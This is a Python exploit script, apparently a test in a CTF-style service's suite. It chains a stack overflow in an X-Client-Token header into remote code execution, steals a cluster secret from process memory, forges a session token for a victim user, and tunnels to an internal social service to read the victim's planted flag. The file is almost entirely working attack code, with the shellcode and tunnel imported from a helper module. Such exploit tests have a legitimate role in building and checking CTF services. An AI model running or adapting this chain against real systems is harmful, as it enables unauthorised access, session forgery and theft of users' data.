#!/usr/bin/env python3
"""End-to-end v1 exploit (no local secret file).

Chain:
  1. victim: register + login (live session) + set profile "about" = FLAG
  2. Front-RCE via the X-Client-Token stack overflow -> shellcode steals the
     victim's cluster_secret out of the front process
  3. forge a v1 session token for the victim uid (truncated session key)
  4. over the RCE tunnel, ask SOCIAL for the victim profile -> std::map

Usage:
  RADIO_HOST=127.0.0.1 RADIO_PORT=18081 python3 tests/exploits/run_v1.py
"""
import os, sys, socket, struct, time, random, string, subprocess
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import front_inprocess as R
import requests

HOST = os.environ.get("RADIO_HOST", "127.0.0.1")
PORT = int(os.environ.get("RADIO_PORT", "8080"))
BASE = "http://%s:%d" % (HOST, PORT)


def _recvn(s, n):
    b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            raise RuntimeError("connection closed")
        b += c
    return b


def _rpc(t, sid, op, payload):
    t.sB.sendall(R.rpc_frame(t.secret, sid, op, payload, rid=1))
    hdr = _recvn(t.sB, 56)
    n = struct.unpack("<I", hdr[12:16])[0]
    return _recvn(t.sB, n) if n else b""


def _svc_ip(version, svc):
    names = subprocess.check_output(["docker", "ps", "--format", "{{.Names}}"]).decode().split()
    name = [n for n in names if n.endswith("-v%d-%s-1" % (version, svc))][0]
    return R.auth_ip(name)          # prefers the *_app network (shared with front)


def main():
    flag = "".join(random.choices(string.ascii_uppercase + string.digits, k=31)) + "="

    # 1) victim with a live session and a flag in profile.about
    s = requests.Session()
    u = "victim%d" % int(time.time())
    s.post(BASE + "/register", json={"username": u, "password": "p"}, timeout=8)
    r = s.post(BASE + "/login", json={"username": u, "password": "p"}, timeout=8)
    uid = r.json()["user_id"]
    s.post(BASE + "/profile/me", json={"about": flag}, timeout=8)
    print("[*] victim uid=%d  flag=%s" % (uid, flag))

    # 2) Front RCE -> stolen cluster_secret (no local file)
    t = R.Tunnel(HOST, PORT)
    print("[*] libc base %s" % hex(t.base))
    print("[*] stolen cluster_secret: %s" % t.secret.decode())

    # 3+4) tunnel to SOCIAL, forge session for the victim, read profile
    t.connect(_svc_ip(1, "social"), 9002)
    tok = ("%016x" % uid + "0" * 20).encode()          # forged v1 token
    resp = _rpc(t, 2, 7, struct.pack("<QQ36s", uid, uid, tok))
    about = resp[1:1 + 512].split(b"\x00")[0]
    print("[*] GET_PROFILE status=%d" % resp[0])
    print("[+] STOLEN FLAG: %s" % about.decode(errors="replace"))
    assert flag.encode() in about, "flag not stolen"
    print("[+] OK")


if __name__ == "__main__":
    main()
